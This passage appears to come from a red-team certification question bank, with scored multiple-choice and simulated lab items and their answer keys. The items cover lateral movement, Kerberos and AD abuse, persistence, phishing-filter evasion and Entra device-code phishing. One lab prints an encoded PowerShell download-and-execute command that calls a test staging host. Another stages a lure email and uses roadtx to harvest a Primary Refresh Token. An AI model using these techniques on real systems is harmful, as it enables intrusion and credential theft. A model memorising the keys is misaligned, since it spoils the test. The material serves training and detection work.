      prompt:
        "The finance VLAN allows no direct egress. You control one host there and one on an adjacent VLAN with egress. Why does an SMB peer-to-peer beacon chain solve this?",
      options: [
        "The finance host links to your egress-capable host over a named pipe (SMB), and only the egress host talks to the redirector — internal link traffic never crosses a proxy or firewall that inspects HTTP(S)",
        "SMB beacons encrypt their traffic with the domain's krbtgt key, making it invisible",
        "Peer-to-peer mode disables the beacon's callback requirement entirely",
        "The finance host tunnels SMB inside HTTPS automatically via the proxy",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Chained peer-to-peer beacons turn one egress point into a tree: internal nodes communicate over named pipes (a protocol the segment already permits host-to-host), while a single pivot carries the consolidated traffic out. It reduces egress IoCs to one flow and survives segmentation — at the cost of a single point of failure at the pivot, which is why operators deploy redundant chains.",
      },
    },
    // ---- Q84 schtasks vs psexec telemetry ----
    {
      idx: 84,
      type: "mcq",
      domain: "Lateral Movement",
      points: 10,
      prompt:
        "Comparing `schtasks /s` remote execution against PsExec-style execution, which telemetry pair is correct?",
      options: [
        "schtasks /s creates a task on the target (Event 4698 in the security log plus Task Scheduler operational-log entries), while PsExec installs a service (Event 7045) — different events, both well-covered detections",
        "Both create services, so both fire 7045 identically",
        "Both create scheduled tasks, so both fire 4698 identically",
        "Neither produces security-log events on default configurations",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Task-scheduler lateral movement registers a task (4698, with 4699/4700-4702 lifecycle events and the Task Scheduler operational channel), while PsExec's service install fires 7045. Choosing between them is choosing which detection surface you accept — and both have mature detection coverage, unlike WMI paths that often rely on the optional WMI-Activity channel.",
      },
    },
    // ---- Q85 practical: rogue task discovery ----
    {
      idx: 85,
      type: "practical",
      domain: "Red Team OPSEC",
      points: 30,
      prompt: "Practical lab — deconflict a rogue scheduled task and pull its staging token for attribution.",
      practical: {
        brief:
          "The SOC opened case 4711: an unauthorized scheduled task on SRV-APP04. It is NOT yours — before the client escalates, deconflict by identifying what the task executes, decode its payload, and fetch the staging script it pulls so the attribution token can be recorded.",
        task:
          "Export the rogue task (root-only artifact on this box), decode its encoded command, retrieve the staging script it downloads, and capture the operator challenge token it carries.",
        format: "rtd{snake_case_words}",
        env: {
          host: "ops-ir",
          user: "op",
          os: "Ubuntu 22.04 (coordination box)",
          motd: "ops-ir — EV-114 coordination console (case 4711)",
          files: {
            "/home/op/notes/ticket-4711.md":
              "SOC ticket 4711: 'unauthorized scheduled task on SRV-APP04\n" +
              "(EdgeTelemetry) — not in our change log.'\n" +
              "Deconflict: task export is mounted root-only on this box —\n" +
              "  sudo cat /mnt/case/srv-app04/tasks/EdgeTelemetry.xml\n" +
              "Decode the captured -enc blob with: base64 -d\n" +
              "Then fetch the staging script it references (curl) and record\n" +
              "the operator challenge token for the attribution report.",
            "/mnt/case/srv-app04/tasks/README.txt":
              "Scheduled-task exports from SRV-APP04 (case 4711).\n" +
              "EdgeTelemetry.xml — root-owned export, author NT AUTHORITY\\SYSTEM,\n" +
              "created 02:41 local. All other tasks map to known change entries.",
            "/mnt/case/srv-app04/case-notes.txt":
              "SRV-APP04 task inventory (case 4711):\n" +
              "  · EdgeTelemetry.xml — UNKNOWN, runs as SYSTEM, hourly\n" +
              "  · NordwindBackup.xml — known (change CHG-2024-0311)\n" +
              "  · HealthMonitor.xml — known (change CHG-2023-3302)",
            "/home/op/notes/attribution.md":
              "Attribution protocol: any non-authorized execution artifact gets\n" +
              "decoded and its staging infrastructure fetched. The operator\n" +
              "challenge token (when present) identifies the tool's campaign.",
            "/home/op/tools/README.md":
              "base64 -d  — decodes the preloaded -enc blob captured from the task\n" +
              "curl <url> — fetches a staging script over the simulated network",
          },
          commands: {
            "sudo cat /mnt/case/srv-app04/tasks/EdgeTelemetry.xml":
              `<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Actions Context="Author">
    <Exec>
      <Command>powershell.exe</Command>
      <Arguments>-WindowStyle Hidden -ExecutionPolicy Bypass -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvAHMAdABhAGcAaQBuAGcALQAwADQALgBlAHYAZAAxADEANAAuAHQAZQBzAHQALwBwAHUAbABsAC4AcABzADEAJwApAA==</Arguments>
    </Exec>
  </Actions>
</Task>`,
            "base64 -d":
              "IEX(New-Object Net.WebClient).DownloadString('http://staging-04.evd114.test/pull.ps1')",
            curl:
              "# pull.ps1 — operator staging (unattributed, case 4711)\n" +
              "$rc = (Get-Random).ToString()\n" +
              "Invoke-WebRequest -Uri \"http://staging-04.evd114.test/handshake/$rc\"\n" +
              "# operator challenge token: rtd{rogue_task_staging_token}",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{rogue_task_staging_token}"],
        explain:
          "The root-only export (via `sudo cat /mnt/case/srv-app04/tasks/EdgeTelemetry.xml`, as the ticket directs) reveals a hidden PowerShell `-enc` blob; `base64 -d` decodes it to a DownloadString against `http://staging-04.evd114.test/pull.ps1`; fetching it with `curl` returns the staging script containing the operator challenge token rtd{rogue_task_staging_token}. This is the standard deconfliction workflow: prove what the artifact does and where it phones home before the client assumes it's your team.",
      },
    },
    // ---- Q86 disputed finding ----
    {
      idx: 86,
      type: "mcq",
      domain: "Engagement Execution",
      points: 10,
      prompt:
        "The client's IAM lead insists your ESC1 finding 'can't be abused because only Domain Computers enroll' — but your exploit ran from a domain-joined workstation. How do you handle the dispute?",
      options: [
        "Reproduce minimally from a standard joined workstation, document the exact enrollment rights and the forged UPN in the evidence, and keep the finding with your reproduction alongside the client's stated position in the report",
        "Withdraw the finding to preserve the relationship",
        "Escalate by email to the client's CISO over the IAM lead's head",
        "Exploit deeper (dump the CA database) to force acceptance",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Findings stand on demonstrated impact: 'Domain Computers enroll' is not a mitigating control when workstations are attacker-controlled by definition. The professional path is a minimal, documented reproduction plus a factual mapping of the misconfiguration — and the report records the client's counterposition and your response transparently. Withdrawing a true finding or escalating destructively both fail the client; exploiting harder to win an argument is a scope violation.",
      },
    },
    // ---- Q87 acl-to-da primitives (multi) ----
    {
      idx: 87,
      type: "multi",
      domain: "Active Directory Attacks",
      points: 10,
      prompt:
        "SharpHound shows your foothold holds several ACL rights. Which of these primitives convert to Domain Admin (or equivalent)? (choose 3)",
      options: [
        "GenericAll on a user account — reset the password or set an SPN and Kerberoast it",
        "WriteProperty (self-member) on the Domain Admins group — add your controlled account as a member",
        "ReadGMSAPassword on the gMSA that runs a domain-admin-class service — compute its password and use its privileges",
        "List Contents on the Domain NC head — enumerate objects faster",
        "Read all properties of a standard user — useful reconnaissance but no privilege",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 2],
        explain:
          "GenericAll is full control (password reset / SPN abuse), self-member WriteProperty on Domain Admins is a one-step membership grant, and gMSA password read yields the account's actual key. The two read-only rights are valuable enumeration aids but carry no escalation — the BloodHound lesson is that write-type edges, not read-type edges, build attack paths.",
      },
    },
    // ---- Q88 sysmon coverage gap ----
    {
      idx: 88,
      type: "mcq",
      domain: "Evasion & AV Bypass",
      points: 10,
      prompt:
        "You lift the client's Sysmon config: events 1 (process create), 3 (network) and 11 (file create) are captured; ProcessAccess is not configured. What is the biggest detection gap for credential theft?",
      options: [
        "No Event ID 10 (ProcessAccess) — LSASS handle requests with access masks like 0x1010 go completely unlogged, which is precisely the mimikatz-class signal",
        "No Event ID 7 (image load) — DLL loads are the only credential-theft indicator",
        "No Event ID 22 (DNS query) — credential theft always requires DNS resolution",
        "None — process create alone is sufficient to detect all credential theft",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Credential dumping is a cross-process memory access: opening lsass.exe with read-dump rights is EID 10 with a distinctive granted-access mask — without that rule, sekurlsa-style theft is invisible to Sysmon regardless of what process did it. Image loads and DNS help other hunts but miss silent dumps; process-create events show the actor but not the access. The remediation is a targeted ProcessAccess rule on lsass.exe (and EDR coverage on top).",
      },
    },
    // ---- Q89 scenario: consent grant audit ----
    {
      idx: 89,
      type: "scenario",
      domain: "Cloud & Entra ID",
      points: 20,
      prompt: "HANDS-ON — Read the Entra audit trail and name the scope that enabled mailbox access.",
      scenario: {
        brief:
          "Blue team found suspicious inbox rules forwarding to an external address and pulled the audit trail. Three users consented to the same third-party app. Identify the delegated permission that made mailbox access possible.",
        artifacts: [
          {
            name: "Entra audit log (consent activity)",
            body:
              "Activity  : Consent to application\n" +
              "App name : Graphics-PDF-Viewer (multi-tenant, publisher UNVERIFIED)\n" +
              "Redirect : https://pdf-view-pro.online/auth\n" +
              "Scopes   : openid, profile, User.Read, Mail.Read (delegated)\n" +
              "Initiated by (success x3 over 40 minutes):\n" +
              "  j.novak (standard user)\n" +
              "  m.reyes (standard user)\n" +
              "  a.hartmann (Privileged Role Administrator)",
          },
          {
            name: "IR note",
            body:
              "Mailbox rules created for j.novak and m.reyes forwarding to\n" +
              "forwarder.pdf-view-pro.online — no sign-ins from unfamiliar IPs,\n" +
              "no password spray activity detected.",
          },
        ],
        task: "Type the delegated scope (as shown in the audit log) that enabled reading the victims' mailboxes.",
        format: "Type the scope name exactly (e.g. Files.Read).",
      },
      answer: {
        type: "input",
        accepted: ["Mail.Read", "mail.read"],
        explain:
          "The attacker never touched a password — the consent grant did the work. Mail.Read (delegated) on the multi-tenant app lets the app's owner call Microsoft Graph to read those users' mailboxes, which is how the forwarding rules were planted without any anomalous sign-in. The publisher-unverified status and non-corporate redirect URI were the audit flags that should have blocked user consent.",
      },
    },
    // ---- Q90 link reputation ----
    {
      idx: 90,
      type: "mcq",
      domain: "Phishing Infrastructure",
      points: 10,
      prompt:
        "Your fresh-domain phishing URL is being blocked as 'Uncategorized' by the client's web filter. Which response is the standard campaign tradecraft?",
      options: [
        "Route the lure through an open redirect on a legitimately categorized trusted domain (or use an already-aged, pre-categorized domain you control), so the pre-click URL carries reputation the filter respects",
        "URL-shorten the link — shorteners inherit good reputation",
        "Deliver the link only inside a QR code so the filter never sees it",
        "Send the payload as an attachment instead, since attachments are never scanned",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Filters score the URL they see: an open redirect on a trusted, categorized domain (a well-known marketing/SaaS pattern) hands you that domain's reputation for the hop, and aged pre-categorized domains avoid the 'new + uncategorized' penalty entirely. Shorteners are commonly blocked or unwrapped, QR codes just move the click off-email (still filtered at the browser), and attachments are scanned more aggressively than links.",
      },
    },
    // ---- Q91 ops journal ----
    {
      idx: 91,
      type: "mcq",
      domain: "Red Team OPSEC",
      points: 10,
      prompt:
        "Your engagement SOP requires a timestamped operations journal, kept in UTC, updated in near-real time. What is the primary reason?",
      options: [
        "Every action must be reconcilable against client telemetry — during deconfliction and post-engagement reporting, 'who did what, to which host, exactly when' is only answerable with a synchronized UTC log",
        "It provides billable-hour evidence for the invoicing department",
        "It replaces the need for the client's own logs during the debrief",
        "UTC timestamps make your C2 infrastructure harder to attribute",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The journal is the red team's half of deconfliction: when the SOC asks 'was that YOUR lsass access at 14:02', only an accurate, timezone-unambiguous record answers it — and it becomes the backbone of the timeline in the final report. It never replaces client telemetry (they correlate against each other), and it has nothing to do with infrastructure attribution.",
      },
    },
    // ---- Q92 appinit dlls ----
    {
      idx: 92,
      type: "mcq",
      domain: "Persistence & Trust Abuse",
      points: 10,
      prompt:
        "Which persistence primitive loads your DLL into every process that initializes user32.dll?",
      options: [
        "AppInit_DLLs (with LoadAppInit_DLLs=1) under HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows — user32-loading processes map your library on start",
        "The Image File Execution Options 'Debugger' value on a system binary",
        "A Run key under HKCU pointing at a loader stub — but only in that user's sessions",
        "A WMI CommandLineEventConsumer, which injects into all new processes",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "AppInit_DLLs is the classic user32-wide injection hook: with LoadAppInit_DLLs enabled, every process that loads user32.dll (in practice, nearly every GUI process) maps the listed library. It is loud — modern Windows defaults it off for signed processes and EDRs watch the value precisely because of this property. IFEO Debugger redirects per-executable, Run keys fire only at logon, and WMI consumers execute commands rather than inject.",
      },
    },
    // ---- Q93 wmi subscription detection ----
    {
      idx: 93,
      type: "mcq",
      domain: "Persistence & Trust Abuse",
      points: 10,
      prompt:
        "Which triple implements WMI permanent-event persistence, and where does it surface for defenders?",
      options: [
        "__EventFilter + CommandLineEventConsumer joined by __FilterToConsumerBinding — visible in the WMI-Activity operational log and Sysmon events 19/20/21 when configured",
        "Win32_ProcessStartTrace plus a Startup folder script, visible in EID 4688",
        "A service, a driver, and a registry key, visible in EID 7045",
        "A RunOnce key plus a BITS job, visible in the BITS event log",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The permanent subscription is three WMI objects: the filter (the trigger), the consumer (the action — here a command line), and the binding that marries them. Persistence lives inside the WMI repository, surviving reboots with no on-disk binary; detection comes from the WMI-Activity operational channel and Sysmon's WMI events (19 filter, 20 consumer, 21 binding) — optional telemetry many estates never enable.",
      },
    },
    // ---- Q94 dcsync vs ntds ----
    {
      idx: 94,
      type: "mcq",
      domain: "Active Directory Attacks",
      points: 10,
      prompt:
        "In a stealth-sensitive engagement, why prefer DCSync over an on-DC NTDS.dit extraction?",
      options: [
        "DCSync exercises the replication protocol over RPC from any system holding the right permissions — no logon session on the DC, no volume-shadow snapshot, no SYSTEM file access; an NTDS.dit dump needs admin on the DC plus typically noisy VSS or reg-save steps",
        "DCSync is completely undetectable because replication traffic is never logged",
        "NTDS.dit files cannot be parsed offline, so extraction is pointless",
        "DCSync works from any unprivileged domain user by default",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The trade is about the footprint on the target: replication requests come from an external host with valid rights (leaving 4662-style object access events on the DC, not interactive-logon and shadow-copy artifacts). It is detectable — replication events and unusual sources are a known hunt — but far quieter than VSS snapshots and SYSTEM-hive saves on the DC itself. And of course it requires the replication rights, not just any user.",
      },
    },
    // ---- Q95 practical: device-code flow ----
    {
      idx: 95,
      type: "practical",
      domain: "Cloud & Entra ID",
      points: 30,
      prompt: "Practical lab — finish a device-code phishing exchange and harvest the PRT marker.",
      practical: {
        brief:
          "Wave 2 of EV-114 used device-code phishing against hybrid-identity staff. A helpdesk user completed the flow at the device-login page; the session artifacts are staged on your cloud console. Finish the exchange with roadtx and mint the Primary Refresh Token to complete the objective.",
        task:
          "Review the staged device-code session artifacts, complete the token exchange with roadtx, then request the PRT and capture the engagement marker it prints.",
        format: "rtd{snake_case_words}",
        env: {
          host: "ops-entra",
          user: "op",
          os: "Ubuntu 22.04 (cloud identity console, roadtx staged)",
          motd: "ops-entra — EV-114 cloud identity console (simulated)",
          files: {
            "/home/op/notes/campaign.md":
              "Device-code phishing, wave 2 (EV-114):\n" +
              "  - lure mails delivered to 58 hybrid-identity staff\n" +
              "  - one victim completed the flow (see loot/victim-signin.log)\n" +
              "Finish the exchange with roadtx: first complete the device-code\n" +
              "session (roadtx devicecode), then request the PRT (roadtx prt).\n" +
              "The PRT step prints the engagement marker.",
            "/home/op/notes/templates/email-draft.txt":
              "Subject: Action required — mailbox reauthentication\n" +
              "IT Service Desk: your session has expired. Approve your sign-in\n" +
              "within 15 minutes: visit https://microsoft.com/devicelogin and\n" +
              "enter the code shown in the follow-up mail (BD7F-QKXM).",
            "/home/op/loot/device-code-session.json":
              '{\n' +
              '  "user_code": "BD7F-QKXM",\n' +
              '  "device_code": "EAQABAAEAAAAAD1UaUVpBYy1nZCU2LVpQeE9X",\n' +
              '  "verification_uri": "https://microsoft.com/devicelogin",\n' +
              '  "interval": 5,\n' +
              '  "expires_in": 900\n' +
              '}',
            "/home/op/loot/victim-signin.log":
              "2024-03-12T08:41:19Z  sign-in: svc_helpdesk@corp.nordwind.test\n" +
              "  flow: Device Code · client: first-party app (Outlook)\n" +
              "  MFA: satisfied (strong auth claim present)\n" +
              "  result: SUCCESS — device grant issued to the requesting session",
            "/home/op/.roadtools/auth.json":
              '{\n' +
              '  "accessToken": "eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsImtpZCI6IjEyMzQ1Njc4OX0...",\n' +
              '  "refreshToken": "0.ARwA6Xk0f-3vN1zQwErTyUiOpAsDfGhJkLzXcVbNm1234567890",\n' +
              '  "cloudAudienceUrn": "urn:federation:MicrosoftOnline"\n' +
              '}',
            "/home/op/.bash_history":
              "roadtx devicecode\n" +
              "roadtx prt",
          },
          commands: {
            "roadtx devicecode":
              "Using staged device-code session (user_code BD7F-QKXM)\n" +
              "Polling token endpoint (interval 5s)...\n" +
              "[+] user completed authentication: svc_helpdesk@corp.nordwind.test\n" +
              "[+] tokens written to /home/op/.roadtools/auth.json\n" +
              "    (access + refresh token for first-party resources)",
            "roadtx prt":
              "Requesting PRT with refresh token...\n" +
              "[+] PRT obtained for svc_helpdesk@corp.nordwind.test\n" +
              "    session key computed · SSO cookie can be generated\n" +
              "    (roadtx browserprt would inject it into a browser session)\n" +
              "engagement marker: rtd{device_code_prt_harvest}",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{device_code_prt_harvest}"],
        explain:
          "The staged artifacts confirm the victim completed the device-code flow (the sign-in log shows the Device Code flow with MFA satisfied for svc_helpdesk). `roadtx devicecode` polls the token endpoint and banks the access/refresh pair into .roadtools/auth.json; `roadtx prt` redeems the refresh token for a Primary Refresh Token — the device-bound SSO credential that then unlocks seamless access to cloud apps as the victim — printing rtd{device_code_prt_harvest}. Device-code phishing is devastating precisely because the victim never types anything into the attacker's page.",
      },
    },
    // ---- Q96 winrm mechanics ----
    {
      idx: 96,
      type: "mcq",
      domain: "Lateral Movement",
      points: 10,
      prompt:
        "You move to WinRM-based execution (winrs / PSRP) against APP02. Which network and process detail is correct?",
      options: [
        "WinRM rides HTTP(S) on 5985/5986 via the WS-Management stack, and the service host (wsmprovhost.exe) spawns your process — no service install, no dropped binary, though 5985 stands out on estates that don't use PS remoting",
        "WinRM multiplexes over SMB 445 named pipes, so it is indistinguishable from file sharing",
        "WinRM requires SMB signing to be enforced before any session can open",
        "WinRM executes commands inside the existing svchost without spawning any new host process",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "WinRM is WS-Man over HTTP (5985) or HTTPS (5986); for interactive remote sessions the WinRM service spawns wsmprovhost.exe as the user's process host. It is artifact-light on disk but network-loud in estates without native PS-remoting usage — and it is yet another authenticated channel, so it inherits the credential you bring (hash via Restricted Admin-style flows aside, WinRM classically wants a ticket or password).",
      },
    },
    // ---- Q97 golden ticket truths (multi) ----
    {
      idx: 97,
      type: "multi",
      domain: "Kerberos Abuse",
      points: 10,
      prompt:
        "You hold the krbtgt AES-256 key and forge TGTs offline. Which statements about golden tickets are TRUE? (choose 3)",
      options: [
        "You can embed arbitrary group SIDs (e.g., the 512 Domain Admins RID) into the PAC",
        "The forged ticket works for usernames that do not exist in the directory",
        "A single krbtgt password reset neutralizes existing golden tickets",
        "No interaction with the KDC is required to mint the ticket — it is forged offline and the KDC trusts its own signature",
        "The DC validates the account's group memberships against the directory on every use",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 3],
        explain:
          "The KDC decrypts and trusts whatever the krbtgt key signs: group SIDs come from the ticket, not the directory, and nonexistent usernames work because the account is never looked up. Forgery happens entirely offline. The catch is key rotation: a krbtgt reset changes the signing key, but the previous key stays valid until the SECOND reset (password history) — so neutralization requires the double-roll procedure, and directory validation of groups never happens on presentation.",
      },
    },
    // ---- Q98 out-brief content ----
    {
      idx: 98,
      type: "mcq",
      domain: "Engagement Execution",
      points: 10,
      prompt:
        "At the out-brief, the SOC lead asks for the single highest-value deliverable to hunt with tomorrow morning. What do you hand over?",
      options: [
        "The detection-improvement package: exact telemetry for every attack step (event IDs and the fields that mattered), your IOCs, and the gaps you exploited — mapped against the engagement timeline",
        "The complete raw transcript archive of every shell session",
        "A list of CVE identifiers you could have used but didn't",
        "The compiled tooling archive so they can test their own detections with it",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The SOC's morning question is 'what should have fired and didn't' — answerable only by mapping each action to the telemetry it produced (or failed to produce) on a timeline they can replay. IOC lists help the hunt, the gap analysis drives engineering priority. Raw transcripts are evidentiary backup, CVEs-that-weren't-used are trivia, and shipping attacker tooling to the client is a legal and handling problem, not a deliverable.",
      },
    },
    // ---- Q99 scenario: ir stand-down ----
    {
      idx: 99,
      type: "scenario",
      domain: "Engagement Execution",
      points: 20,
      prompt: "HANDS-ON — Apply the engagement's IR-hold protocol.",
      scenario: {
        brief:
          "Day 9, 14:02. The client SOC is investigating a separate possible intrusion on one of your implanted hosts and asks you to hold. Read the engagement status and the ROE clause, then decide what happens to your implant on that host.",
        artifacts: [
          {
            name: "engagement status (EV-114, day 9)",
            body:
              "Active implants: APP02, FILESRV01, INTRANET-WEB\n" +
              "Persistence installed: 2 scheduled tasks (APP02), 1 WMI subscription (FILESRV01)\n" +
              "Queued: credential harvest on FILESRV01 tonight 22:00 (in window)",
          },
          {
            name: "ROE §7 — IR hold",
            body:
              "On IR hold: operator ceases ALL tasking against affected assets,\n" +
              "keeps implants dormant (long sleep, no jobs), preserves session\n" +
              "state, and joins the deconfliction bridge within 1 hour. Implant\n" +
              "removal only at client request. Non-affected assets continue per\n" +
              "plan.",
          },
          {
            name: "bridge log 14:02",
            body:
              "SOC duty officer: 'We are investigating a possible unrelated\n" +
              "intrusion on INTRANET-WEB. Hold all red activity on that host\n" +
              "until further notice. Other hosts unaffected.'",
          },
        ],
        task: "What do you do with the INTRANET-WEB implant?",
        format: "Pick one option.",
      },
      options: [
        "Stop all tasking and set the implant dormant (long sleep, no jobs) while preserving its state, join the bridge within the hour, and leave APP02/FILESRV01 running per the note",
        "Kill the implant immediately so your footprint is off INTRANET-WEB while IR works",
        "Keep tasking it quietly — the IR investigation is unrelated and your activity blends in",
        "Remove all persistence across the entire estate right away, just to be safe",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The ROE defines the hold precisely: dormant implant, preserved state, bridge within the hour, removal only on request — a killed implant destroys the session the client may later want resumed, and continued tasking risks contaminating a live IR investigation on that host. The other hosts are explicitly unaffected, so the FILESRV01 harvest (inside its change window) proceeds. The correct answer is disciplined pausing, not unilateral cleanup and not business as usual.",
      },
    },
    // ---- Q100 remediation handoff ----
    {
      idx: 100,
      type: "mcq",
      domain: "Engagement Execution",
      points: 10,
      prompt:
        "Final deliverable for remediation planning. Which artifact set lets the client's teams actually act on your engagement?",
      options: [
        "A complete change inventory: every account and credential created or modified, every persistence mechanism installed (with removal steps), every configuration change, plus the IOC list and per-finding detection guidance",
        "A summary email with the top three findings",
        "The C2 server database export, unfiltered",
        "A re-run of an automated vulnerability scanner against the same scope",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Remediation is an inventory problem: unless every planted account, task, subscription, GPO edit and credential change is enumerated with removal instructions, the client is hunting from memory — and your engagement never actually ends. The IOC list and detection guidance turn your work into durable hardening. A summary email is not actionable, a raw C2 export is a data-handling liability, and a scanner report answers a different question entirely.",
      },
    },
  ],
};



